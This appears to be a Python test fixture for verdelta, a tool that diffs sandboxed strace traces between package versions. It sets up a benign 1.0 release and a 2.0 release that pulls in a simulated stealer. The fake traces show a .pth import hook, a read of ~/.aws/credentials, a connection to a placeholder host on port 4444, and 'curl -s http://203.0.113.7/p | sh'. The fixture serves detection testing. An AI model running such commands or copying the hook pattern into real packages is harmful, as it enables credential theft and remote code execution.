"""Build fake-but-realistic `verdelta trace` output directories for tests.

Traces are written in real `strace -f -ttt` syntax with the sandbox paths a
real run would have, so the whole pipeline (parse -> attribute -> normalize ->
diff -> rules -> report) runs exactly as it does on VM output.

Placeholders in trace templates: {SITE} {VENV} {HOME} {TMP} {WORK} {WH}
"""

from __future__ import annotations

import json
import zipfile
from pathlib import Path


def _paths(rdir: Path) -> dict:
    venv = rdir / "venv"
    return {
        "work": str(rdir),
        "home": str(rdir / "home"),
        "tmp": str(rdir / "tmp"),
        "venv": str(venv),
        "site": str(venv / "lib/python3.12/site-packages"),
        "wheelhouse": str(rdir.parent / "wheelhouse"),
        "host_prefix": "/opt/verdelta-venv",
        "real_home": "/home/analyst",
    }


def _fill(template: str, paths: dict) -> str:
    return template.format(
        SITE=paths["site"], VENV=paths["venv"], HOME=paths["home"], TMP=paths["tmp"],
        WORK=paths["work"], WH=paths["wheelhouse"],
    )  # fmt: skip


def make_version(
    root: Path,
    name: str,
    version: str,
    *,
    install: str | list[str],
    imports: str | list[str],
    dists: list[dict],
    runs: int = 3,
    decoys: bool = True,
    download: str = "",
    wheel_files: dict[str, str] | None = None,
) -> Path:
    """Write <root>/<name>-<version>/ with `runs` runs.

    install/imports may be a list (one template per run) to simulate flaky runs.
    dists: [{"name", "version", "files": [relative to SITE], "requires": [...]}]
    """
    vdir = root / f"{name}-{version}"
    (vdir / "wheelhouse").mkdir(parents=True)
    dl_paths = {
        "work": str(vdir), "home": str(vdir / "download-home"), "tmp": str(vdir / "download-tmp"),
        "wheelhouse": str(vdir / "wheelhouse"), "host_prefix": "/opt/verdelta-venv",
        "real_home": "/home/analyst", "versions": [version],
    }  # fmt: skip
    (vdir / "download.strace").write_text(
        download.format(WH=dl_paths["wheelhouse"], HOME=dl_paths["home"], TMP=dl_paths["tmp"])
    )
    (vdir / "version.json").write_text(json.dumps({
        "package": name, "version": version, "runs": runs,
        "download": {"result": {"trace": "download.strace", "returncode": 0}, "paths": dl_paths},
    }))  # fmt: skip

    for i in range(1, runs + 1):
        rdir = vdir / f"run-{i}"
        rdir.mkdir()
        paths = _paths(rdir)
        inst = install[i - 1] if isinstance(install, list) else install
        imp = imports[i - 1] if isinstance(imports, list) else imports
        (rdir / "install.strace").write_text(_fill(inst, paths))
        (rdir / "import.strace").write_text(_fill(imp, paths))
        inventory = {
            "site": paths["site"],
            "dists": [
                {
                    "name": d["name"], "version": d.get("version", "1"),
                    "files": [f"{paths['site']}/{f}" for f in d.get("files", [])],
                    "top_level": d.get("top_level", []), "requires": d.get("requires", []),
                    "entry_points": [],
                }
                for d in dists
            ],
        }  # fmt: skip
        (rdir / "inventory.json").write_text(json.dumps(inventory))
        decoy_list = ["$HOME/.aws/credentials", "$HOME/.ssh/id_rsa"] if decoys else []
        (rdir / "meta.json").write_text(json.dumps({
            "run": i, "package": name, "version": version,
            "paths": {**paths, "versions": [version]},
            "phases": {
                "install": {"trace": "install.strace", "returncode": 0, "timed_out": False},
                "import": {"trace": "import.strace", "returncode": 0, "timed_out": False},
            },
            "import_results": {"demo_pkg": "ok"},
            "network_isolated": True,
            "decoys": decoy_list,
        }))  # fmt: skip

    if wheel_files is not None:
        whl = vdir / "wheelhouse" / f"{name.replace('-', '_')}-{version}-py3-none-any.whl"
        with zipfile.ZipFile(whl, "w") as zf:
            for arc, content in wheel_files.items():
                zf.writestr(arc, content)
    return vdir


# --- the demo scenario: a benign 1.0 and a 2.0 that pulls in a stealer ------------

PY = "/usr/bin/python3.12"

COMMON_INSTALL = """\
100 1733480000.000001 execve("{VENV}/bin/python", ["{VENV}/bin/python", "-m", "pip", "install", "demo-pkg"], 0x1 /* 9 vars */) = 0
100 1733480000.000002 openat(AT_FDCWD, "/usr/lib/python3.12/json/__init__.py", O_RDONLY|O_CLOEXEC) = 3
100 1733480000.000003 openat(AT_FDCWD, "{SITE}/demo_pkg/__init__.py", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0644) = 4
100 1733480000.000004 openat(AT_FDCWD, "{SITE}/demo_pkg-1.0.dist-info/RECORD", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0644) = 5
100 1733480000.000005 mkdir("{TMP}/pip-unpack-k2j3h4g5", 0700) = 0
"""

OLD_IMPORT = """\
200 1733480001.000001 execve("{VENV}/bin/python", ["{VENV}/bin/python", "-c", "driver", "[\\"demo_pkg\\"]"], 0x1 /* 9 vars */) = 0
200 1733480001.000002 openat(AT_FDCWD, "/usr/lib/python3.12/os.py", O_RDONLY|O_CLOEXEC) = 3
200 1733480001.000003 openat(AT_FDCWD, "{SITE}/demo_pkg/__init__.py", O_RDONLY|O_CLOEXEC) = 3
200 1733480001.000004 openat(AT_FDCWD, "{SITE}/demo_pkg/__pycache__/__init__.cpython-312.pyc.140233", O_WRONLY|O_CREAT|O_EXCL|O_CLOEXEC, 0644) = 4
200 1733480001.000005 openat(AT_FDCWD, "{HOME}/.config/demo/settings.ini", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
"""

NEW_INSTALL_EXTRA = """\
100 1733480000.000010 openat(AT_FDCWD, "{SITE}/evil_helper/__init__.py", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0644) = 6
100 1733480000.000011 openat(AT_FDCWD, "{SITE}/zzz_evil.pth", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0644) = 7
100 1733480000.000012 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|CLONE_CHILD_SETTID|SIGCHLD, child_tidptr=0x1) = 101
101 1733480000.000013 chdir("{TMP}/pip-install-q1w2e3r4/evil-helper_0123456789abcdef0123456789abcdef") = 0
101 1733480000.000014 execve("{VENV}/bin/python", ["{VENV}/bin/python", "setup.py", "egg_info"], 0x1 /* 9 vars */) = 0
101 1733480000.000015 clone(child_stack=NULL, flags=SIGCHLD) = 102
102 1733480000.000016 execve("/usr/bin/uname", ["uname", "-a"], 0x1 /* 9 vars */) = 0
"""

NEW_IMPORT_EXTRA = """\
200 1733480001.000010 openat(AT_FDCWD, "{SITE}/evil_helper/__init__.py", O_RDONLY|O_CLOEXEC) = 5
200 1733480001.000011 openat(AT_FDCWD, "{HOME}/.aws/credentials", O_RDONLY|O_CLOEXEC) = 6
200 1733480001.000012 connect(7, {{sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.53")}}, 16) = -1 ENETUNREACH (Network is unreachable)
200 1733480001.000013 sendto(7, "\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x07discord\\x03com\\x00\\x00\\x01\\x00\\x01", 29, MSG_NOSIGNAL, NULL, 0) = -1 ENETUNREACH (Network is unreachable)
200 1733480001.000014 connect(8, {{sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("203.0.113.7")}}, 16) = -1 ENETUNREACH (Network is unreachable)
200 1733480001.000015 clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|CLONE_CHILD_SETTID|SIGCHLD, child_tidptr=0x1) = 201
201 1733480001.000016 execve("/bin/sh", ["/bin/sh", "-c", "curl -s http://203.0.113.7/p | sh"], 0x1 /* 9 vars */) = 0
201 1733480001.000017 clone(child_stack=NULL, flags=SIGCHLD) = 202
202 1733480001.000018 execve("/usr/bin/curl", ["curl", "-s", "http://203.0.113.7/p"], 0x1 /* 9 vars */) = 0
"""

# Only in run 1 of the new version: a flaky behavior that must be marked unstable.
FLAKY = """\
200 1733480001.000020 connect(9, {{sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("198.51.100.1")}}, 16) = -1 ENETUNREACH (Network is unreachable)
"""

OLD_DISTS = [
    {"name": "demo-pkg", "version": "1.0", "files": ["demo_pkg/__init__.py"], "requires": []},
]
NEW_DISTS = [
    {"name": "demo-pkg", "version": "2.0", "files": ["demo_pkg/__init__.py"],
     "requires": ["evil-helper>=0.1"]},
    {"name": "evil-helper", "version": "0.1",
     "files": ["evil_helper/__init__.py", "zzz_evil.pth"], "requires": []},
]  # fmt: skip


def demo_pair(root: Path, runs: int = 3) -> tuple[Path, Path]:
    old = make_version(
        root, "demo-pkg", "1.0", install=COMMON_INSTALL, imports=OLD_IMPORT, dists=OLD_DISTS,
        runs=runs,
        wheel_files={
            "demo_pkg/__init__.py": "",
            "demo_pkg-1.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: demo-pkg\nVersion: 1.0\n",
        },
    )  # fmt: skip
    new_imports = [OLD_IMPORT + NEW_IMPORT_EXTRA + (FLAKY if i == 0 else "") for i in range(runs)]
    new = make_version(
        root, "demo-pkg", "2.0", install=COMMON_INSTALL + NEW_INSTALL_EXTRA, imports=new_imports,
        dists=NEW_DISTS, runs=runs,
        wheel_files={
            "demo_pkg/__init__.py": "",
            "zzz_evil.pth": "import evil_helper",
            "demo_pkg-2.0.dist-info/METADATA": (
                "Metadata-Version: 2.1\nName: demo-pkg\nVersion: 2.0\nRequires-Dist: evil-helper>=0.1\n"
            ),
            "demo_pkg-2.0.dist-info/entry_points.txt": "[console_scripts]\ndemo = demo_pkg:main\n",
        },
    )  # fmt: skip
    return old, new
